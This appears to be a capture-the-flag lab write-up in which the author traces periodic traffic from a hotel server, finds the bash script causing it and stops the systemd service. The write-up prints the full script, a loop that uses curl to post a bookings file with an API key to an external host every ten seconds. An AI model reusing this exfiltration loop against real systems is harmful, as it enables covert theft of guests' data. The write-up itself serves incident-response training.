Advent of Networking Side Quest: The Hotel Data Leak



The ISP reported that the hotel network was sending data to 192.0.2.44 every 10 seconds. Wireshark led me to SRV-HOTEL, the staff-site server at 10.0.30.20. A script on that server was posting the hotel’s bookings file to the external host.



The investigation



I used Wireshark to inspect traffic involving the flagged address. The capture showed HTTP/JSON traffic between 192.0.2.44 and SRV-HOTEL. One response was HTTP/1.1 201 Created, which fit the /upload path I later found in the script.



The destination host in the hotel network was 10.0.30.20, which the quest identifies as SRV-HOTEL.



Finding the process



I listed the running processes on SRV-HOTEL with:



Bash





ps auxww







The process list showed PID 1181 running /bin/bash /usr/local/bin/hotel-sync.sh. Its child process ran sleep 10, matching the traffic interval.



I inspected the script at /usr/local/bin/hotel-sync.sh:



Bash





cat /usr/local/bin/hotel-sync.sh







The script revealed the source of the traffic:



Bash





\#!/bin/bash

FILE=/srv/hotel/bookings.json

HOST=192.0.2.44

KEY="\[redacted]"



while true; do

&#x20; if ping -c 1 -W 2 "$HOST" > /dev/null; then

&#x20;   curl -s -X POST \\

&#x20;     -H "Content-Type: application/json" \\

&#x20;     -H "X-API-Key: $KEY" \\

&#x20;     --data-binary "@$FILE" \\

&#x20;     "http://$HOST/upload" > /dev/null

&#x20; fi

&#x20; sleep 10

done







The script checked whether the external host responded to ping. If it did, curl sent /srv/hotel/bookings.json to http://192.0.2.44/upload with an API key. Then the script waited 10 seconds and repeated the check.



The first flag was in a comment inside the original script. I’ve left its value out of this public write-up.



Stopping the traffic



The process list identified PID 1181. To stop that process directly, send it a normal termination signal:



Bash





kill 1181







The script runs as the hotel-sync systemd service. kill targets one process, while systemd manages the service and may restart a process that exits, depending on the service’s resstart policy. Stop the service through systemd:



Bash





systemctl stop hotel-sync

systemctl status hotel-sync







After stopping the service, wait 20 seconds and confirm that no data reaches 192.0.2.44. The lab awards the second flag when the traffic stops for that period.



What I learned



A regular traffic pattern can point to an automated task. In this case, the 10-second delay in the process list matched the repeated network traffic. Reading the script showed exactly which file it sent and where it sent it.





